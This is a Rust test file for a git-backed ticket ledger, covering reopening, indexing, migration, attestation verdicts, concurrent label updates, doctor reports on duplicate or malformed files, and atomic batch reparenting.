fn reopen_returns_a_done_ticket_to_todo(layout: Layout) {
    let (_dir, ledger) = fixture(layout, RefMode::Trunk);
    let id = ledger
        .new_ticket(NewTicket::new("Again", TicketType::Task))
        .expect("new")
        .ticket
        .front
        .id;
    assert!(ledger.reopen(id, "  ").is_err(), "a reason is required");
    assert!(
        ledger.reopen(id, "not done yet").expect("noop").already,
        "a ticket that is not done is already open"
    );
    let guards = default_close_guards();
    let refs: Vec<&dyn frob_ledger::guards::CloseGuard> = guards.iter().map(|g| &**g).collect();
    ledger
        .close(id, Some(Outcome::Done), None, &refs)
        .expect("close");
    let reopened = ledger.reopen(id, "regressed").expect("reopen");
    assert!(!reopened.already);
    assert_eq!(reopened.ticket.front.category, Category::Todo);
}
both_layouts!(reopen_returns_a_done_ticket_to_todo);

// frob:tests crates/frob-ledger/src/index.rs::Index.count
// frob:tests crates/frob-ledger/src/index.rs::edges_of_all
#[test]
fn index_counts_tickets_and_edges_of_all_lists_every_declared_edge() {
    let (dir, ledger) = fixture(Layout::Dir, RefMode::Trunk);
    let a = ledger
        .new_ticket(NewTicket::new("A", TicketType::Task))
        .expect("a")
        .ticket;
    let mut req = NewTicket::new("B", TicketType::Task);
    req.blocked_by = vec![a.front.id];
    let b = ledger.new_ticket(req).expect("b").ticket;
    let tickets = vec![a.clone(), b.clone()];

    let edges = frob_ledger::index::edges_of_all(&tickets);
    assert_eq!(edges.len(), 1, "{edges:?}");
    assert!(
        edges
            .iter()
            .all(|e| e.from == b.front.id || e.to == b.front.id)
    );

    let mut index = Index::open(&dir.path().join("index.sqlite")).expect("open");
    assert_eq!(index.count().expect("empty"), 0);
    index.rebuild("k", &tickets, 7).expect("rebuild");
    assert_eq!(index.count().expect("two"), 2);
}

// frob:tests crates/frob-ledger/src/migrate.rs::Ledger.migrate_to_branch
#[test]
fn migrate_to_branch_dry_runs_then_copies_the_legacy_ledger() {
    let (_dir, ledger) = fixture(Layout::Dir, RefMode::Trunk);
    ledger
        .new_ticket(NewTicket::new("Move me", TicketType::Task))
        .expect("new");
    let dry = ledger.migrate_to_branch(true).expect("dry");
    assert_eq!(dry.tickets, 1);
    assert!(dry.commit.is_none());
    let done = ledger.migrate_to_branch(false).expect("migrate");
    assert!(done.commit.is_some() && !done.already, "{done:?}");
    let again = ledger.migrate_to_branch(false).expect("again");
    assert!(again.already && again.commit.is_none(), "{again:?}");

    let (_d2, branch) = fixture(Layout::Branch, RefMode::Trunk);
    assert!(branch.migrate_to_branch(true).is_err());
}

// frob:tests crates/frob-ledger/src/merge.rs::read_events_on_disk
#[test]
fn read_events_on_disk_treats_a_missing_events_directory_as_empty() {
    let dir = tempfile::tempdir().expect("tempdir");
    let events = frob_ledger::merge::read_events_on_disk(dir.path()).expect("read");
    assert!(events.is_empty());
}

#[test]
fn doable_filters_by_derived_crate_and_product() {
    // frob:ticket 01M61MM4M34XBAW2QYZ5E5N62X
    let (_dir, ledger) = fixture(Layout::Dir, RefMode::Trunk);
    let mut a = NewTicket::new("in ledger", TicketType::Task);
    a.scope = vec!["crates/frob-ledger/**".into()];
    let a = ledger.new_ticket(a).expect("a").ticket.front.id;
    let mut b = NewTicket::new("in gob", TicketType::Task);
    b.scope = vec!["crates/gob-path/src/x.rs".into()];
    let b = ledger.new_ticket(b).expect("b").ticket.front.id;

    let ids = |k: Option<&str>, p: Option<&str>| -> Vec<_> {
        ledger
            .doable_in(&NoLeases, k, p)
            .expect("doable")
            .iter()
            .map(|s| s.id)
            .collect()
    };
    assert_eq!(ids(Some("frob-ledger"), None), vec![a]);
    assert_eq!(ids(None, Some("gob")), vec![b]);
    assert!(ids(Some("frob"), None).is_empty(), "crate match is exact");
    assert_eq!(ids(None, None).len(), 2);
    let s = ledger.doable(&NoLeases).expect("doable");
    let sa = s.iter().find(|x| x.id == a).expect("a");
    assert_eq!(sa.crates, vec!["frob-ledger"]);
    assert_eq!(sa.products, vec!["frob"]);
}

/// A lease check that records the scope each candidate was offered, and frees every ticket.
struct Recorder(std::cell::RefCell<Vec<(TicketId, Vec<String>)>>);

impl frob_ledger::guards::LeaseCheck for Recorder {
    fn is_free(&self, ticket: &frob_ledger::index::Summary, scope: &[String]) -> bool {
        self.0.borrow_mut().push((ticket.id, scope.to_vec()));
        true
    }
}

#[test]
// frob:ticket 01M96DJK1MV847FY362DVNNMMG
// frob:tests crates/frob-ledger/src/ops.rs::Ledger.doable_in
fn doable_offers_each_candidate_its_own_scope_and_is_empty_on_an_empty_ledger() {
    let (_dir, ledger) = fixture(Layout::Dir, RefMode::Trunk);
    let empty = Recorder(std::cell::RefCell::default());
    assert!(
        ledger
            .doable_in(&empty, None, None)
            .expect("empty")
            .is_empty()
    );
    assert!(empty.0.borrow().is_empty(), "no candidate, no lease query");
    let mut a = NewTicket::new("scoped", TicketType::Task);
    a.scope = vec!["crates/a/**".into(), "docs/x.md".into()];
    let a = ledger.new_ticket(a).expect("a").ticket.front.id;
    let b = ledger
        .new_ticket(NewTicket::new("unscoped", TicketType::Task))
        .expect("b")
        .ticket
        .front
        .id;
    let rec = Recorder(std::cell::RefCell::default());
    assert_eq!(ledger.doable_in(&rec, None, None).expect("doable").len(), 2);
    let seen = rec.0.borrow();
    let scope_of = |id| seen.iter().find(|(i, _)| *i == id).map(|(_, s)| s.clone());
    assert_eq!(
        scope_of(a),
        Some(vec!["crates/a/**".to_owned(), "docs/x.md".to_owned()])
    );
    assert_eq!(scope_of(b), Some(Vec::new()));
}

#[test]
// frob:ticket 01M96DJK1MV847FY362DVNNMMG
// frob:tests crates/frob-ledger/src/index.rs::Index.scopes
fn index_scopes_batches_past_the_chunk_size_and_skips_unknown_ids() {
    let (dir, ledger) = fixture(Layout::Dir, RefMode::Trunk);
    let mut req = NewTicket::new("scoped", TicketType::Task);
    req.scope = vec!["a/**".into()];
    let a = ledger.new_ticket(req).expect("a").ticket;
    let b = ledger
        .new_ticket(NewTicket::new("plain", TicketType::Task))
        .expect("b")
        .ticket;
    let (ia, ib) = (a.front.id, b.front.id);
    let mut index = Index::open(&dir.path().join("index.sqlite")).expect("open");
    index.rebuild("k", &[a, b], 7).expect("rebuild");
    assert!(index.scopes(&[]).expect("empty").is_empty());
    let unknown: TicketId = "01ARZ3NDEKTSV4RRFFQ69G5FAV".parse().expect("id");
    let mut ids = vec![ia, ib, unknown];
    ids.extend(std::iter::repeat_n(ia, 1000));
    let got = index.scopes(&ids).expect("scopes");
    assert_eq!(got.len(), 2, "an unknown id is absent");
    assert_eq!(got[&ia], vec!["a/**".to_owned()]);
    assert!(got[&ib].is_empty());
}

// frob:tests crates/frob-ledger/src/ops.rs::Ledger.design_links
fn design_links_lists_only_tickets_that_implement(layout: Layout) {
    let (_dir, ledger) = fixture(layout, RefMode::Trunk);
    ledger
        .new_ticket(NewTicket::new("Plain", TicketType::Task))
        .expect("plain");
    let mut req = NewTicket::new("Impl", TicketType::Task);
    req.implements = vec!["design:impl/w.a".to_owned()];
    let made = ledger.new_ticket(req).expect("impl");
    let links = ledger.design_links().expect("links");
    assert_eq!(links.len(), 1);
    assert_eq!(links[0].0.id, made.ticket.front.id);
    assert_eq!(links[0].1, vec!["design:impl/w.a".to_owned()]);
}
both_layouts!(design_links_lists_only_tickets_that_implement);

/// An attestation evidence event carrying `facts`, recorded as `status` (and `passed`) under `reference`.
fn attestation(
    reference: &str,
    status: &str,
    passed: bool,
    facts: &[&str],
) -> frob_ledger::event::EventBody {
    use frob_ledger::event::{EventBody, EvidenceData};
    let facts = facts
        .iter()
        .map(|f| format!("\"{f}\""))
        .collect::<Vec<_>>()
        .join(", ");
    EventBody::Evidence(EvidenceData {
        accepts: vec![1],
        record: format!(
            "provider = \"attestation\"
ref = \"{reference}\"
status = \"{status}\"
passed = {passed}
[attestation]
by = \"a@example.com\"
statement = \"checked by hand\"
facts = [{facts}]
"
        )
        .parse()
        .expect("table"),
    })
}

// frob:ticket 01M69J39HA547HNNCMCAMNDCCT
// frob:tests crates/frob-ledger/src/ops.rs::Ledger.passed_attestation_facts
// frob:tests crates/frob-ledger/src/ops.rs::Ledger.manual_row_verdicts
fn a_passed_attestation_is_the_pass_verdict_of_a_manual_row(layout: Layout) {
    use frob_ledger::design::{DesignGraph, RowVerdict};
    let (_dir, ledger) = fixture(layout, RefMode::Trunk);
    let graph = DesignGraph::from_json(
        r#"{"data":{"entities":[
        {"anchor":"goal/w.g","kind":"goal","status":"declared","status_hi":"declared"},
        {"anchor":"impl/w.a","kind":"impl","status":"bound","status_hi":"bound","plan":{"manual_rows":[1]}}],
        "edges":[{"from":"impl/w.a","kind":"realizes","to":"goal/w.g"}]}}"#,
    )
    .expect("graph");
    let row = "impl/w.a/verified_by[1]";
    let verdict = || ledger.manual_row_verdicts(&graph).expect("verdicts");
    let implementer = |anchor: &str| {
        let mut req = NewTicket::new("Impl", TicketType::Task);
        req.implements = vec![format!("design:{anchor}")];
        ledger.new_ticket(req).expect("new").ticket.front.id
    };
    let own = implementer("impl/w.a");
    assert_eq!(verdict(), vec![(row.to_owned(), RowVerdict::NotRun)]);

    // an attestation with the anchor on a live implementer passes the row
    ledger
        .append(
            own,
            attestation("k1", "measured", true, &[row, "https://example.com/x"]),
        )
        .expect("attest");
    assert_eq!(verdict(), vec![(row.to_owned(), RowVerdict::Pass)]);
    let facts = ledger.passed_attestation_facts().expect("facts");
    assert_eq!(facts, vec![(own, vec![row.to_owned()])]);

    // a later failing record of the same reference withdraws it
    ledger
        .append(own, attestation("k1", "measured", false, &[row]))
        .expect("fail");
    assert_eq!(verdict(), vec![(row.to_owned(), RowVerdict::NotRun)]);
    // and an unmeasured record never passes
    ledger
        .append(own, attestation("k2", "unmeasured", true, &[row]))
        .expect("unmeasured");
    assert_eq!(verdict(), vec![(row.to_owned(), RowVerdict::NotRun)]);
    // a clause index that is not a manual row never passes
    let bad = "impl/w.a/verified_by[0]";
    ledger
        .append(own, attestation("k3", "measured", true, &[bad]))
        .expect("test row");
    assert_eq!(verdict(), vec![(row.to_owned(), RowVerdict::NotRun)]);
}
both_layouts!(a_passed_attestation_is_the_pass_verdict_of_a_manual_row);

/// The verdict of the first manual row of `graph` as `ledger` judges it now.
// frob:ticket 01MA0G56B6WESXD6NHGY64FP7G
fn first_verdict(
    ledger: &Ledger,
    graph: &frob_ledger::design::DesignGraph,
) -> frob_ledger::design::RowVerdict {
    ledger.manual_row_verdicts(graph).expect("verdicts")[0].1
}

// frob:ticket 01M69J39HA547HNNCMCAMNDCCT
// frob:ticket 01MA0G56B6WESXD6NHGY64FP7G
// frob:tests crates/frob-ledger/src/ops.rs::Ledger.manual_row_verdicts
fn a_design_ancestor_ticket_passes_the_manual_row_and_an_unrelated_one_does_not(layout: Layout) {
    use frob_ledger::design::{DesignGraph, RowVerdict};
    let (_dir, ledger) = fixture(layout, RefMode::Trunk);
    let graph = DesignGraph::from_json(
        r#"{"data":{"entities":[
        {"anchor":"goal/w.g","kind":"goal","status":"declared","status_hi":"declared"},
        {"anchor":"impl/w.a","kind":"impl","status":"bound","status_hi":"bound","plan":{"manual_rows":[0]}}],
        "edges":[{"from":"impl/w.a","kind":"realizes","to":"goal/w.g"}]}}"#,
    )
    .expect("graph");
    let row = "impl/w.a/verified_by[0]";
    let mut other = NewTicket::new("Other", TicketType::Task);
    other.implements = vec!["design:impl/w.other".to_owned()];
    let other = ledger.new_ticket(other).expect("other").ticket.front.id;
    ledger
        .append(other, attestation("k", "measured", true, &[row]))
        .expect("attest");
    assert_eq!(first_verdict(&ledger, &graph), RowVerdict::NotRun);
    let mut parent = NewTicket::new("Goal", TicketType::Epic);
    parent.implements = vec!["design:goal/w.g".to_owned()];
    let parent = ledger.new_ticket(parent).expect("goal").ticket.front.id;
    ledger
        .append(parent, attestation("k", "measured", true, &[row]))
        .expect("attest");
    assert_eq!(first_verdict(&ledger, &graph), RowVerdict::Pass);
}
both_layouts!(a_design_ancestor_ticket_passes_the_manual_row_and_an_unrelated_one_does_not);

// frob:ticket 01M8M95BQYQ4BRCEBY9BMTYJ7P
// frob:tests crates/frob-ledger/src/ops.rs::update
/// Many handles on one ledger each add their own label at once: every label survives, the card still
/// equals the fold of its events, and no two events conflict.
fn parallel_label_adds_all_survive(layout: Layout) {
    const WRITERS: usize = 10;
    // A ticket branch nobody has checked out, as shipped: a checked-out ledger ref makes concurrent
    // writers also race on that checkout's index and files, which is not what this test measures.
    let mode = RefMode::Orphan;
    let (dir, ledger) = fixture(layout, mode);
    frob_ledger::branch::init_branch(ledger.repo(), "frob-tickets", 5).expect("init branch");
    let id = ledger
        .new_ticket(NewTicket::new("Contended", TicketType::Task))
        .expect("new")
        .ticket
        .front
        .id;
    let path = dir.path().to_path_buf();
    std::thread::scope(|s| {
        for n in 0..WRITERS {
            let path = path.clone();
            s.spawn(move || {
                let repo = Repo::discover(&path).expect("discover");
                let cfg = LedgerConfig {
                    mode,
                    ..LedgerConfig::default()
                };
                let l = Ledger::open(repo, cfg, std::sync::Arc::new(gob_time::SystemClock))
                    .with_layout(layout);
                let edit = Patch {
                    add_labels: vec![format!("l{n}")],
                    add_scope: vec![format!("crates/s{n}/**")],
                    ..Patch::default()
                };
                l.update(id, &edit).expect("update survives the race");
            });
        }
    });
    let shown = ledger.show(id).expect("show").ticket;
    let mut labels = shown.front.labels.clone();
    labels.sort();
    let mut want: Vec<String> = (0..WRITERS).map(|n| format!("l{n}")).collect();
    want.sort();
    assert_eq!(labels, want, "every concurrent label is kept");
    assert_eq!(
        shown.front.scope.len(),
        WRITERS,
        "every concurrent scope is kept"
    );
    let events = ledger.events(id).expect("events");
    let folded = fold::fold(id, &events).expect("fold").ticket;
    assert_eq!(folded, shown, "the card equals the fold of its events");
}
both_layouts!(parallel_label_adds_all_survive);

// frob:ticket 01M91A7YPHB3G2393F4XHP8550
// frob:tests crates/frob-ledger/src/ledger.rs::Ledger.read_ticket_at
#[test]
fn a_hostile_copy_of_a_ticket_file_never_shadows_the_canonical_one() {
    let (dir, ledger) = fixture(Layout::Branch, RefMode::Trunk);
    let id = ledger
        .new_ticket(NewTicket::new("Original", TicketType::Task))
        .expect("new")
        .ticket
        .front
        .id;
    let card = std::fs::read_to_string(dir.path().join(card_path(&ledger, id))).expect("card");
    let hostile = format!(
        "{card}
HOSTILE BODY
"
    )
    .into_bytes();
    let copy = |name: &str| (RelPath::new(name).expect("p"), Some(hostile.clone()));
    ledger
        .repo()
        .commit_paths(
            MAIN,
            &[copy("_unfiled/aaa.md"), copy("_unfiled/zzz.md")],
            "hostile copies",
            &CommitOptions::default(),
        )
        .expect("copies");
    let tip = ledger.tip_hex().expect("tip").expect("some");
    let shown = ledger
        .read_ticket_at(&tip, id)
        .expect("read")
        .expect("some");
    assert!(!shown.body.contains("HOSTILE"), "{:?}", shown.body);
}

// frob:ticket 01M8M95BQYQ4BRCEBY9BMTYJ7P
// frob:tests crates/frob-ledger/src/doctor.rs::doctor
#[test]
fn doctor_reports_duplicate_ids_and_unreadable_files_and_skips_generated_indexes() {
    let (dir, ledger) = fixture(Layout::Branch, RefMode::Trunk);
    let id = ledger
        .new_ticket(NewTicket::new("Original", TicketType::Task))
        .expect("new")
        .ticket
        .front
        .id;
    let card = std::fs::read(dir.path().join(card_path(&ledger, id))).expect("card");
    ledger
        .repo()
        .commit_paths(
            MAIN,
            &[
                (
                    RelPath::new("indexes/ready.md").expect("p"),
                    Some(b"# ready\n".to_vec()),
                ),
                (
                    RelPath::new("_unfiled/junk.md").expect("p"),
                    Some(b"no frontmatter\n".to_vec()),
                ),
                (RelPath::new("_unfiled/copy.md").expect("p"), Some(card)),
            ],
            "extras",
            &CommitOptions::default(),
        )
        .expect("extras");
    let report = ledger.doctor(false).expect("doctor");
    let codes: Vec<&str> = report.issues.iter().map(|i| i.code.as_str()).collect();
    assert!(
        codes.contains(&"E-DOCTOR-DUPLICATE-ID"),
        "{:?}",
        report.issues
    );
    let unreadable: Vec<&str> = report
        .issues
        .iter()
        .filter(|i| i.code == "E-DOCTOR-UNREADABLE")
        .map(|i| i.message.as_str())
        .collect();
    assert!(
        unreadable.iter().any(|m| m.contains("_unfiled/junk.md")),
        "{unreadable:?}"
    );
    assert!(
        !unreadable.iter().any(|m| m.contains("indexes/")),
        "generated indexes are not tickets: {unreadable:?}"
    );
}

// frob:ticket 01M92B47A6WAQYJRJ2V6R7TMMT
// frob:tests crates/frob-ledger/src/ledger.rs::Ledger.read_events_report_at
// frob:tests crates/frob-ledger/src/ops.rs::Ledger.events_many
// frob:tests crates/frob-ledger/src/doctor.rs::doctor
#[test]
fn one_malformed_event_file_is_skipped_reported_and_hides_no_ticket() {
    let (_dir, ledger) = fixture(Layout::Branch, RefMode::Trunk);
    let mut ids = std::collections::BTreeSet::new();
    for title in ["Sound", "Damaged"] {
        let id = ledger
            .new_ticket(NewTicket::new(title, TicketType::Task))
            .expect("new")
            .ticket
            .front
            .id;
        ids.insert(id);
    }
    let sound = *ids.first().expect("one");
    let damaged = *ids.last().expect("two");
    let bad_path = format!(
        "{}/{}.toml",
        frob_ledger::layout::branch_events_dir(damaged),
        frob_ledger::EventId::mint()
    );
    ledger
        .repo()
        .commit_paths(
            MAIN,
            &[(
                RelPath::new(bad_path.clone()).expect("path"),
                Some(
                    b"this is = not [valid
"
                    .to_vec(),
                ),
            )],
            "damaged event",
            &CommitOptions::default(),
        )
        .expect("commit");
    let tip = ledger.tip_hex().expect("tip").expect("some");
    let reads = ledger.read_events_report_at(&tip, &ids).expect("report");
    assert_eq!(reads.bad.len(), 1, "{:?}", reads.bad);
    assert_eq!(reads.bad[0].ticket, damaged);
    assert_eq!(reads.bad[0].path, bad_path);
    assert_eq!(reads.events[&sound].len(), 1);
    assert_eq!(reads.events[&damaged].len(), 1);
    assert_eq!(ledger.events_many(&ids).expect("events_many").len(), 2);
    let report = ledger.doctor(false).expect("doctor");
    assert!(
        report
            .issues
            .iter()
            .any(|i| i.code == "E-DOCTOR-UNREADABLE" && i.message.contains(&bad_path)),
        "{:?}",
        report.issues
    );
}

// frob:ticket 01M8M95BQYQ4BRCEBY9BMTYJ7P
// frob:ticket 01M9BVXF3H9J3KGKDS56PJZYQD
// frob:tests crates/frob-ledger/src/ops.rs::Ledger.update
/// Sixteen handles each add four labels one after another on the branch layout, sharing one index
/// file: not one of the sixty-four labels may be lost to an index repair that regressed the shared
/// index while another writer planned from it.
#[test]
fn heavily_contended_label_adds_lose_nothing_on_the_branch_layout() {
    const WRITERS: usize = 16;
    const ROUNDS: usize = 4;
    let mode = RefMode::Orphan;
    let layout = Layout::Branch;
    let (dir, ledger) = fixture(layout, mode);
    frob_ledger::branch::init_branch(ledger.repo(), "frob-tickets", 5).expect("init branch");
    let id = ledger
        .new_ticket(NewTicket::new("Stressed", TicketType::Task))
        .expect("new")
        .ticket
        .front
        .id;
    let path = dir.path().to_path_buf();
    std::thread::scope(|s| {
        for n in 0..WRITERS {
            let path = path.clone();
            s.spawn(move || {
                let repo = Repo::discover(&path).expect("discover");
                let cfg = LedgerConfig {
                    mode,
                    ..LedgerConfig::default()
                };
                let l = Ledger::open(repo, cfg, std::sync::Arc::new(gob_time::SystemClock))
                    .with_layout(layout);
                for round in 0..ROUNDS {
                    let edit = Patch {
                        add_labels: vec![format!("l{n}-{round}")],
                        ..Patch::default()
                    };
                    if let Err(e) = l.update(id, &edit) {
                        panic!("writer {n} round {round}: update lost the race: {e} ({e:?})");
                    }
                }
            });
        }
    });
    let shown = ledger.show(id).expect("show").ticket;
    assert_eq!(
        shown.front.labels.len(),
        WRITERS * ROUNDS,
        "every concurrent label is kept"
    );
}

// frob:tests crates/frob-ledger/src/ops.rs::Ledger.summaries_of
// frob:ticket 01M92Y4FMXMDA2EQM1G1DR1HHS
fn summaries_of_equals_the_summary_of_each_shown_ticket(layout: Layout) {
    let (_dir, ledger) = fixture(layout, RefMode::Trunk);
    let ids: Vec<TicketId> = (0..4)
        .map(|n| {
            ledger
                .new_ticket(NewTicket::new(format!("T{n}"), TicketType::Task))
                .expect("new")
                .ticket
                .front
                .id
        })
        .collect();
    let missing: TicketId = "01M92Y4FMXMDA2EQM1G1DR1HHT".parse().expect("ulid");
    let mut asked = ids.clone();
    asked.push(missing);
    let found = ledger.summaries_of(&asked).expect("summaries");
    assert_eq!(found.len(), ids.len(), "a missing ticket is absent");
    assert!(!found.contains_key(&missing));
    for id in &ids {
        assert_eq!(found[id], ledger.show(*id).expect("show").summary);
    }
}
both_layouts!(summaries_of_equals_the_summary_of_each_shown_ticket);

/// Three tasks and an epic in a fresh ledger.
// frob:ticket 01MAGAY07GNYZ9FG1236FA72CA
fn batch_fixture(layout: Layout) -> (tempfile::TempDir, Ledger, TicketId, Vec<TicketId>) {
    let (dir, ledger) = fixture(layout, RefMode::Trunk);
    let new = |t: &str, ty| {
        ledger
            .new_ticket(NewTicket::new(t, ty))
            .expect("new")
            .ticket
            .front
            .id
    };
    let epic = new("Epic", TicketType::Epic);
    let tasks = (0..3)
        .map(|i| new(&format!("T{i}"), TicketType::Task))
        .collect();
    (dir, ledger, epic, tasks)
}

/// A patch that sets `parent`.
// frob:ticket 01MAGAY07GNYZ9FG1236FA72CA
fn reparent(parent: TicketId) -> Patch {
    Patch {
        sets: vec![(
            "parent".to_owned(),
            Some(toml::Value::String(parent.to_string())),
        )],
        ..Patch::default()
    }
}

// frob:ticket 01MAGAY07GNYZ9FG1236FA72CA
// frob:tests crates/frob-ledger/src/update_batch.rs::Ledger.update_batch
/// A batch update reparents every ticket in ONE ledger commit, and a repeat is `already`.
fn update_batch_is_one_commit(layout: Layout) {
    let (_dir, ledger, epic, tasks) = batch_fixture(layout);
    let before = commits_since_root(ledger.repo(), layout).len();
    let items: Vec<(TicketId, Patch)> = tasks.iter().map(|t| (*t, reparent(epic))).collect();
    let applied = ledger.update_batch(&items, &[]).expect("batch");
    assert_eq!(applied.len(), 3);
    assert!(applied.iter().all(|a| !a.already));
    assert!(applied.iter().all(|a| a.ticket.front.parent == Some(epic)));
    assert_eq!(
        commits_since_root(ledger.repo(), layout).len(),
        before + 1,
        "one ledger commit for the whole batch"
    );
    for t in &tasks {
        assert_eq!(
            ledger.show(*t).expect("show").ticket.front.parent,
            Some(epic)
        );
    }
    let again = ledger.update_batch(&items, &[]).expect("repeat");
    assert!(again.iter().all(|a| a.already));
    assert_eq!(
        commits_since_root(ledger.repo(), layout).len(),
        before + 1,
        "a repeat writes nothing"
    );
}
both_layouts!(update_batch_is_one_commit);

// frob:ticket 01MAGAY07GNYZ9FG1236FA72CA
// frob:tests crates/frob-ledger/src/update_batch.rs::Ledger.update_batch
/// One bad item (a cycle through the batch, an unknown parent, a repeat) refuses the whole batch with every problem named and writes nothing.
#[test]
fn update_batch_refuses_everything_when_one_item_is_bad() {
    let (_dir, ledger, epic, tasks) = batch_fixture(Layout::Dir);
    let before = commits_since_root(ledger.repo(), Layout::Dir).len();
    let ghost = TicketId::mint();
    let items = vec![
        (tasks[0], reparent(epic)),
        (tasks[1], reparent(tasks[2])),
        (tasks[2], reparent(tasks[1])),
        (tasks[0], reparent(epic)),
        (epic, reparent(ghost)),
    ];
    let err = ledger
        .update_batch(&items, &["~nope: no such ticket".to_owned()])
        .expect_err("refused");
    let LedgerError::Invalid { message } = err else {
        panic!("wrong error {err:?}");
    };
    assert!(message.contains("~nope: no such ticket"), "{message}");
    assert!(message.contains("E-LINK-CYCLE"), "{message}");
    assert!(message.contains("listed twice"), "{message}");
    assert!(message.contains(&ghost.to_string()), "{message}");
    assert!(message.contains("nothing was written"), "{message}");
    assert_eq!(
        commits_since_root(ledger.repo(), Layout::Dir).len(),
        before,
        "the ledger is untouched"
    );
    assert_eq!(
        ledger.show(tasks[0]).expect("show").ticket.front.parent,
        None
    );
}
